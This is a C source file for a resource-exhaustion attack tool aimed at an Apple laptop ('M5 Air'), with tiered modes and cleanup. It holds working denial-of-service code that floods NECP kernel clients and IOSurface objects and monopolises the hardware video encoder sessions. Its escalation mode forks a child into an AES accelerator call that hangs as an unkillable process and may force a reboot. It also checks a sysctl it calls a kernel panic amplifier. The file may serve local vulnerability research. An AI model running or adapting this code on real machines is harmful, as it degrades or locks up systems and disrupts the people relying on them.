/*
 * combined_exhaustion.c — Combined Resource Exhaustion Attack Chain
 *
 * Tests multi-vector resource exhaustion on M5 Air:
 *   Vector 1: NECP client allocation (kernel memory)
 *   Vector 2: IOSurface creation (virtual memory / kernel objects)
 *   Vector 3: VideoToolbox encoder session monopolization (HW resource)
 *   Vector 4: AES accelerator fork-hang (kernel thread lockup)
 *   Vector 5: vm.panic_ws_crash sysctl (panic amplifier — READ ONLY by default)
 *
 * SAFETY: This tool has tiered modes:
 *   --measure    : Baseline measurements only (safe)
 *   --necp       : NECP exhaustion only (recoverable)
 *   --iosurface  : IOSurface exhaustion only (recoverable)
 *   --encoder    : Encoder session monopolization only (recoverable)
 *   --combined   : All vectors simultaneously (CAUTION: may degrade system)
 *   --check-panic: Check if vm.panic_ws_crash is writable (READ test only)
 *   --escalate   : Combined + AES hang (DANGER: may require reboot)
 *
 * Compile: clang -o combined_exhaustion combined_exhaustion.c \
 *          -framework IOKit -framework CoreFoundation \
 *          -framework VideoToolbox -framework CoreMedia \
 *          -framework CoreVideo
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <time.h>
#include <errno.h>
#include <sys/sysctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <mach/mach.h>
#include <mach/host_info.h>
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>

/* VideoToolbox */
#include <VideoToolbox/VideoToolbox.h>
#include <CoreMedia/CoreMedia.h>
#include <CoreVideo/CoreVideo.h>

/* NECP syscall */
extern int necp_open(int flags);
extern int necp_client_action(int necp_fd, uint32_t action,
                              void *client_id, size_t client_id_len,
                              void *buffer, size_t buffer_size);

/* IOSurface — use IOKit path */
#include <IOSurface/IOSurface.h>

#define MAX_NECP_FDS      500
#define MAX_NECP_CLIENTS  2000   /* per fd */
#define MAX_IOSURFACES    5000
#define MAX_ENCODER_SESSIONS 40
#define MEASURE_INTERVAL_MS 500

/* Globals for cleanup */
static int g_necp_fds[MAX_NECP_FDS];
static int g_necp_fd_count = 0;
static IOSurfaceRef g_surfaces[MAX_IOSURFACES];
static int g_surface_count = 0;
static VTCompressionSessionRef g_encoders[MAX_ENCODER_SESSIONS];
static int g_encoder_count = 0;
static volatile int g_running = 1;

static void signal_handler(int sig) {
    g_running = 0;
    fprintf(stderr, "\n[!] Signal %d — cleaning up...\n", sig);
}

/* ========== System Metrics ========== */

typedef struct {
    uint64_t free_pages;
    uint64_t active_pages;
    uint64_t inactive_pages;
    uint64_t wire_pages;
    uint64_t compressor_pages;
    uint64_t total_mb;
    uint64_t free_mb;
    uint64_t wired_mb;
    double load_1m;
    int process_count;
} SystemMetrics;

static int get_metrics(SystemMetrics *m) {
    memset(m, 0, sizeof(*m));

    /* VM stats */
    vm_statistics64_data_t vm_stat;
    mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
    kern_return_t kr = host_statistics64(mach_host_self(), HOST_VM_INFO64,
                                          (host_info64_t)&vm_stat, &count);
    if (kr != KERN_SUCCESS) return -1;

    vm_size_t page_size;
    host_page_size(mach_host_self(), &page_size);

    m->free_pages = vm_stat.free_count;
    m->active_pages = vm_stat.active_count;
    m->inactive_pages = vm_stat.inactive_count;
    m->wire_pages = vm_stat.wire_count;
    m->compressor_pages = vm_stat.compressor_page_count;
    m->free_mb = (m->free_pages * page_size) / (1024 * 1024);
    m->wired_mb = (m->wire_pages * page_size) / (1024 * 1024);
    m->total_mb = ((m->free_pages + m->active_pages + m->inactive_pages +
                    m->wire_pages + m->compressor_pages) * page_size) / (1024 * 1024);

    /* Load average */
    double loadavg[1];
    getloadavg(loadavg, 1);
    m->load_1m = loadavg[0];

    /* Process count */
    int mib[3] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL };
    size_t len = 0;
    sysctl(mib, 3, NULL, &len, NULL, 0);
    m->process_count = (int)(len / sizeof(struct kinfo_proc));

    return 0;
}

static void print_metrics(const char *label, SystemMetrics *m) {
    printf("  [%s] free=%lluMB wired=%lluMB compressor=%llu pages load=%.2f procs=%d\n",
           label, m->free_mb, m->wired_mb, m->compressor_pages, m->load_1m, m->process_count);
}

static void print_delta(SystemMetrics *before, SystemMetrics *after) {
    int64_t wired_delta = (int64_t)after->wired_mb - (int64_t)before->wired_mb;
    int64_t free_delta = (int64_t)after->free_mb - (int64_t)before->free_mb;
    int64_t comp_delta = (int64_t)after->compressor_pages - (int64_t)before->compressor_pages;
    printf("  [DELTA] wired=%+lldMB free=%+lldMB compressor=%+lld pages load=%.2f→%.2f\n",
           wired_delta, free_delta, comp_delta, before->load_1m, after->load_1m);
}

/* ========== Vector 1: NECP Exhaustion ========== */

static int necp_exhaust(int target_fds, int clients_per_fd) {
    printf("\n=== VECTOR 1: NECP Client Exhaustion ===\n");
    printf("  Target: %d fds × %d clients = %d total\n",
           target_fds, clients_per_fd, target_fds * clients_per_fd);

    SystemMetrics before, after;
    get_metrics(&before);
    print_metrics("BEFORE", &before);

    int total_clients = 0;
    struct timespec start, now;
    clock_gettime(CLOCK_MONOTONIC, &start);

    for (int i = 0; i < target_fds && g_running; i++) {
        int fd = necp_open(0);
        if (fd < 0) {
            printf("  [!] necp_open failed at fd %d: %s\n", i, strerror(errno));
            break;
        }
        g_necp_fds[g_necp_fd_count++] = fd;

        for (int j = 0; j < clients_per_fd && g_running; j++) {
            uint8_t client_id[16] = {0};
            /* Action 1 = ADD */
            uint8_t params[32];
            memset(params, 0, sizeof(params));
            params[0] = 1;  /* NECP_CLIENT_PARAMETER_APPLICATION */
            params[1] = 4;  /* length */

            int ret = necp_client_action(fd, 1, client_id, sizeof(client_id),
                                          params, sizeof(params));
            if (ret == 0) {
                total_clients++;
            } else if (j == 0) {
                /* First failure on this fd — log it */
                printf("  [!] client_action ADD failed on fd %d: %s\n", i, strerror(errno));
                break;
            }
        }

        /* Progress every 50 fds */
        if ((i + 1) % 50 == 0) {
            clock_gettime(CLOCK_MONOTONIC, &now);
            double elapsed = (now.tv_sec - start.tv_sec) + (now.tv_nsec - start.tv_nsec) / 1e9;
            printf("  [PROGRESS] %d fds, %d clients, %.1fs, %.0f clients/sec\n",
                   g_necp_fd_count, total_clients, elapsed, total_clients / elapsed);
        }
    }

    clock_gettime(CLOCK_MONOTONIC, &now);
    double elapsed = (now.tv_sec - start.tv_sec) + (now.tv_nsec - start.tv_nsec) / 1e9;

    get_metrics(&after);
    print_metrics("AFTER", &after);
    print_delta(&before, &after);
    printf("  [RESULT] %d fds, %d clients in %.2fs (%.0f clients/sec)\n",
           g_necp_fd_count, total_clients, elapsed, total_clients / elapsed);

    return total_clients;
}

static void necp_cleanup(void) {
    for (int i = 0; i < g_necp_fd_count; i++) {
        close(g_necp_fds[i]);
    }
    printf("  [CLEANUP] Closed %d NECP fds\n", g_necp_fd_count);
    g_necp_fd_count = 0;
}

/* ========== Vector 2: IOSurface Exhaustion ========== */

static int iosurface_exhaust(int count, int surface_size) {
    printf("\n=== VECTOR 2: IOSurface Object Exhaustion ===\n");
    printf("  Target: %d surfaces × %dx%d pixels\n", count, surface_size, surface_size);

    SystemMetrics before, after;
    get_metrics(&before);
    print_metrics("BEFORE", &before);

    struct timespec start, now;
    clock_gettime(CLOCK_MONOTONIC, &start);

    for (int i = 0; i < count && g_running; i++) {
        int width = surface_size, height = surface_size, bpe = 4;
        int pf = 0x42475241; /* BGRA */
        CFNumberRef w = CFNumberCreate(NULL, kCFNumberIntType, &width);
        CFNumberRef h = CFNumberCreate(NULL, kCFNumberIntType, &height);
        CFNumberRef b = CFNumberCreate(NULL, kCFNumberIntType, &bpe);
        CFNumberRef p = CFNumberCreate(NULL, kCFNumberIntType, &pf);
        const void *keys[] = { kIOSurfaceWidth, kIOSurfaceHeight,
                                kIOSurfaceBytesPerElement, kIOSurfacePixelFormat };
        const void *vals[] = { w, h, b, p };
        CFDictionaryRef props = CFDictionaryCreate(NULL, keys, vals, 4,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

        IOSurfaceRef surface = IOSurfaceCreate(props);
        CFRelease(props); CFRelease(w); CFRelease(h); CFRelease(b); CFRelease(p);
        if (!surface) {
            printf("  [!] IOSurfaceCreate failed at %d\n", i);
            break;
        }
        g_surfaces[g_surface_count++] = surface;

        if ((i + 1) % 1000 == 0) {
            clock_gettime(CLOCK_MONOTONIC, &now);
            double elapsed = (now.tv_sec - start.tv_sec) + (now.tv_nsec - start.tv_nsec) / 1e9;
            printf("  [PROGRESS] %d surfaces in %.1fs\n", g_surface_count, elapsed);
        }
    }

    clock_gettime(CLOCK_MONOTONIC, &now);
    double elapsed = (now.tv_sec - start.tv_sec) + (now.tv_nsec - start.tv_nsec) / 1e9;

    get_metrics(&after);
    print_metrics("AFTER", &after);
    print_delta(&before, &after);
    printf("  [RESULT] %d surfaces in %.2fs (%.0f/sec)\n",
           g_surface_count, elapsed, g_surface_count / elapsed);

    return g_surface_count;
}

static void iosurface_cleanup(void) {
    for (int i = 0; i < g_surface_count; i++) {
        CFRelease(g_surfaces[i]);
    }
    printf("  [CLEANUP] Released %d IOSurfaces\n", g_surface_count);
    g_surface_count = 0;
}

/* ========== Vector 3: VideoToolbox Encoder Monopolization ========== */

static void encoder_output_callback(void *ctx, void *src, OSStatus status,
                                     VTEncodeInfoFlags flags, CMSampleBufferRef buf) {
    /* no-op — just hold the session */
}

static int encoder_exhaust(int target_sessions) {
    printf("\n=== VECTOR 3: VideoToolbox HW Encoder Monopolization ===\n");
    printf("  Target: %d sessions (global limit ~32)\n", target_sessions);

    SystemMetrics before, after;
    get_metrics(&before);
    print_metrics("BEFORE", &before);

    int hw_sessions = 0;
    int sw_fallback = 0;

    for (int i = 0; i < target_sessions && g_running; i++) {
        VTCompressionSessionRef session = NULL;

        /* Request HW encoder */
        CFMutableDictionaryRef spec = CFDictionaryCreateMutable(
            NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        CFDictionarySetValue(spec,
            kVTVideoEncoderSpecification_RequireHardwareAcceleratedVideoEncoder,
            kCFBooleanTrue);

        OSStatus status = VTCompressionSessionCreate(
            NULL, 1920, 1080, kCMVideoCodecType_H264,
            spec, NULL, NULL, encoder_output_callback, NULL, &session);

        CFRelease(spec);

        if (status == noErr && session) {
            g_encoders[g_encoder_count++] = session;
            hw_sessions++;
        } else {
            /* Try without HW requirement to see if SW fallback works */
            status = VTCompressionSessionCreate(
                NULL, 1920, 1080, kCMVideoCodecType_H264,
                NULL, NULL, NULL, encoder_output_callback, NULL, &session);
            if (status == noErr && session) {
                g_encoders[g_encoder_count++] = session;
                sw_fallback++;
            } else {
                printf("  [!] Session creation failed at %d: status=%d\n", i, (int)status);
                break;
            }
        }
    }

    get_metrics(&after);
    print_metrics("AFTER", &after);
    print_delta(&before, &after);
    printf("  [RESULT] %d HW sessions + %d SW fallback = %d total\n",
           hw_sessions, sw_fallback, g_encoder_count);

    return hw_sessions;
}

static void encoder_cleanup(void) {
    for (int i = 0; i < g_encoder_count; i++) {
        VTCompressionSessionInvalidate(g_encoders[i]);
        CFRelease(g_encoders[i]);
    }
    printf("  [CLEANUP] Released %d encoder sessions\n", g_encoder_count);
    g_encoder_count = 0;
}

/* ========== Vector 4: AES Accelerator Fork Hang ========== */
/* WARNING: This creates unkillable processes. Only used in --escalate mode. */

static int aes_hang_test(void) {
    printf("\n=== VECTOR 4: AES Accelerator Fork Hang (DANGEROUS) ===\n");

    io_service_t service = IOServiceGetMatchingService(
        kIOMainPortDefault,
        IOServiceMatching("AppleS8000AESAccelerator"));

    if (!service) {
        printf("  [!] AppleS8000AESAccelerator not found\n");
        return -1;
    }

    io_connect_t conn;
    kern_return_t kr = IOServiceOpen(service, mach_task_self(), 0, &conn);
    IOObjectRelease(service);

    if (kr != KERN_SUCCESS) {
        printf("  [!] IOServiceOpen failed: 0x%x\n", kr);
        return -1;
    }

    printf("  [*] AES connection open. Forking child to trigger hang...\n");
    printf("  [WARNING] Child process will become unkillable!\n");

    pid_t child = fork();
    if (child == 0) {
        /* Child — this will hang */
        uint64_t input[4] = {0};
        uint32_t output_cnt = 0;
        IOConnectCallScalarMethod(conn, 2, input, 4, NULL, &output_cnt);
        _exit(0); /* Never reached */
    } else if (child > 0) {
        printf("  [*] Child PID %d forked — waiting 5s for hang confirmation...\n", child);
        sleep(5);

        int status;
        pid_t result = waitpid(child, &status, WNOHANG);
        if (result == 0) {
            printf("  [CONFIRMED] Child PID %d is hung (unkillable zombie)\n", child);
            /* Don't SIGKILL — it won't work and we know it */
            return 1;
        } else {
            printf("  [*] Child exited (no hang this time)\n");
            return 0;
        }
    }

    IOServiceClose(conn);
    return -1;
}

/* ========== Vector 5: vm.panic_ws_crash Check ========== */

static int check_panic_sysctl(void) {
    printf("\n=== VECTOR 5: vm.panic_ws_crash Sysctl Check ===\n");

    int val = 0;
    size_t len = sizeof(val);
    int ret = sysctlbyname("vm.panic_ws_crash", &val, &len, NULL, 0);

    if (ret == 0) {
        printf("  [*] vm.panic_ws_crash current value: %d (READ OK)\n", val);
        printf("  [*] If set to 1, any working-set crash triggers kernel panic\n");
        printf("  [*] NOT writing — this is a read-only check\n");
        return val;
    } else {
        printf("  [!] Cannot read vm.panic_ws_crash: %s\n", strerror(errno));
        return -1;
    }
}

/* ========== Combined Attack ========== */

static void run_combined(int include_aes) {
    printf("\n╔══════════════════════════════════════════════╗\n");
    printf("║  COMBINED RESOURCE EXHAUSTION ATTACK CHAIN   ║\n");
    printf("╚══════════════════════════════════════════════╝\n");

    SystemMetrics baseline, mid1, mid2, mid3, final_m;
    get_metrics(&baseline);
    printf("\n--- BASELINE ---\n");
    print_metrics("SYSTEM", &baseline);

    /* Phase 1: Monopolize HW encoders (fastest, blocks other video apps) */
    encoder_exhaust(MAX_ENCODER_SESSIONS);
    get_metrics(&mid1);
    print_delta(&baseline, &mid1);

    if (!g_running) goto cleanup;

    /* Phase 2: IOSurface kernel object exhaustion */
    iosurface_exhaust(MAX_IOSURFACES, 64);  /* 64x64 = small but many kernel objects */
    get_metrics(&mid2);
    print_delta(&baseline, &mid2);

    if (!g_running) goto cleanup;

    /* Phase 3: NECP kernel memory exhaustion (heaviest vector) */
    necp_exhaust(MAX_NECP_FDS, MAX_NECP_CLIENTS);
    get_metrics(&mid3);
    print_delta(&baseline, &mid3);

    if (!g_running) goto cleanup;

    /* Phase 4 (optional): AES hang — creates permanent damage */
    if (include_aes) {
        printf("\n  [!!!] ESCALATION: AES fork hang will create unkillable process\n");
        printf("  [!!!] System may require reboot after this point\n");
        aes_hang_test();
    }

    /* Final measurement */
    printf("\n--- FINAL STATE ---\n");
    get_metrics(&final_m);
    print_metrics("FINAL", &final_m);
    print_delta(&baseline, &final_m);

    /* Hold resources for observation */
    printf("\n  [*] Holding all resources. Press Ctrl-C to release and exit.\n");
    printf("  [*] Monitor system responsiveness — try launching apps, encoding video, etc.\n");

    while (g_running) {
        sleep(1);
        get_metrics(&final_m);
        /* Only print if significant change */
        static uint64_t last_wired = 0;
        if (final_m.wired_mb != last_wired) {
            print_metrics("LIVE", &final_m);
            last_wired = final_m.wired_mb;
        }
    }

cleanup:
    printf("\n--- CLEANUP ---\n");
    encoder_cleanup();
    iosurface_cleanup();
    necp_cleanup();

    SystemMetrics post;
    get_metrics(&post);
    printf("\n--- POST-CLEANUP ---\n");
    print_metrics("RECOVERED", &post);
    print_delta(&baseline, &post);
}

/* ========== Measure Mode ========== */

static void run_measure(void) {
    printf("\n=== BASELINE MEASUREMENT MODE (SAFE) ===\n");

    SystemMetrics m;
    get_metrics(&m);
    print_metrics("BASELINE", &m);

    /* Check sysctl */
    check_panic_sysctl();

    /* Check what services are available */
    io_service_t aes = IOServiceGetMatchingService(
        kIOMainPortDefault, IOServiceMatching("AppleS8000AESAccelerator"));
    printf("\n  [*] AppleS8000AESAccelerator: %s\n", aes ? "FOUND" : "NOT FOUND");
    if (aes) IOObjectRelease(aes);

    /* Test single NECP fd */
    int fd = necp_open(0);
    printf("  [*] necp_open: %s (fd=%d)\n", fd >= 0 ? "SUCCESS" : "FAILED", fd);
    if (fd >= 0) close(fd);

    /* Test single IOSurface */
    {
        int w16 = 16, h16 = 16, bpe4 = 4, pf_bgra = 0x42475241;
        CFNumberRef sw = CFNumberCreate(NULL, kCFNumberIntType, &w16);
        CFNumberRef sh = CFNumberCreate(NULL, kCFNumberIntType, &h16);
        CFNumberRef sb = CFNumberCreate(NULL, kCFNumberIntType, &bpe4);
        CFNumberRef sp = CFNumberCreate(NULL, kCFNumberIntType, &pf_bgra);
        const void *sk[] = { kIOSurfaceWidth, kIOSurfaceHeight, kIOSurfaceBytesPerElement, kIOSurfacePixelFormat };
        const void *sv[] = { sw, sh, sb, sp };
        CFDictionaryRef sprops = CFDictionaryCreate(NULL, sk, sv, 4,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        IOSurfaceRef surf = IOSurfaceCreate(sprops);
        printf("  [*] IOSurfaceCreate: %s\n", surf ? "SUCCESS" : "FAILED");
        if (surf) CFRelease(surf);
        CFRelease(sprops); CFRelease(sw); CFRelease(sh); CFRelease(sb); CFRelease(sp);
    }

    /* Test single encoder */
    VTCompressionSessionRef session = NULL;
    CFMutableDictionaryRef spec = CFDictionaryCreateMutable(
        NULL, 0, &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFDictionarySetValue(spec,
        kVTVideoEncoderSpecification_RequireHardwareAcceleratedVideoEncoder,
        kCFBooleanTrue);
    OSStatus st = VTCompressionSessionCreate(
        NULL, 1920, 1080, kCMVideoCodecType_H264,
        spec, NULL, NULL, encoder_output_callback, NULL, &session);
    CFRelease(spec);
    printf("  [*] VTCompressionSession (HW): %s\n", st == noErr ? "SUCCESS" : "FAILED");
    if (session) {
        VTCompressionSessionInvalidate(session);
        CFRelease(session);
    }

    printf("\n  [*] All vectors available. System ready for exhaustion testing.\n");
}

/* ========== Main ========== */

static void usage(const char *prog) {
    fprintf(stderr, "Usage: %s <mode>\n", prog);
    fprintf(stderr, "  --measure       Baseline measurements only (SAFE)\n");
    fprintf(stderr, "  --necp          NECP exhaustion only\n");
    fprintf(stderr, "  --iosurface     IOSurface exhaustion only\n");
    fprintf(stderr, "  --encoder       Encoder session monopolization only\n");
    fprintf(stderr, "  --combined      All vectors simultaneously (CAUTION)\n");
    fprintf(stderr, "  --check-panic   Check vm.panic_ws_crash (READ ONLY)\n");
    fprintf(stderr, "  --escalate      Combined + AES hang (DANGER: may require reboot)\n");
}

int main(int argc, char *argv[]) {
    if (argc < 2) {
        usage(argv[0]);
        return 1;
    }

    signal(SIGINT, signal_handler);
    signal(SIGTERM, signal_handler);

    printf("=== Combined Resource Exhaustion Tool — M5 Air ===\n");
    printf("  PID: %d  UID: %d\n", getpid(), getuid());

    if (strcmp(argv[1], "--measure") == 0) {
        run_measure();
    } else if (strcmp(argv[1], "--necp") == 0) {
        necp_exhaust(MAX_NECP_FDS, MAX_NECP_CLIENTS);
        printf("  [*] Holding NECP resources. Ctrl-C to release.\n");
        while (g_running) sleep(1);
        necp_cleanup();
    } else if (strcmp(argv[1], "--iosurface") == 0) {
        iosurface_exhaust(MAX_IOSURFACES, 64);
        printf("  [*] Holding IOSurfaces. Ctrl-C to release.\n");
        while (g_running) sleep(1);
        iosurface_cleanup();
    } else if (strcmp(argv[1], "--encoder") == 0) {
        encoder_exhaust(MAX_ENCODER_SESSIONS);
        printf("  [*] Holding encoder sessions. Ctrl-C to release.\n");
        while (g_running) sleep(1);
        encoder_cleanup();
    } else if (strcmp(argv[1], "--combined") == 0) {
        run_combined(0);
    } else if (strcmp(argv[1], "--check-panic") == 0) {
        check_panic_sysctl();
    } else if (strcmp(argv[1], "--escalate") == 0) {
        printf("\n  [!!!] ESCALATION MODE — includes AES fork hang\n");
        printf("  [!!!] This WILL create unkillable processes\n");
        printf("  [!!!] System may require REBOOT\n");
        printf("  [!!!] Press Ctrl-C within 5 seconds to abort...\n");
        for (int i = 5; i > 0 && g_running; i--) {
            printf("  [!!!] %d...\n", i);
            sleep(1);
        }
        if (g_running) {
            run_combined(1);
        }
    } else {
        usage(argv[0]);
        return 1;
    }

    return 0;
}
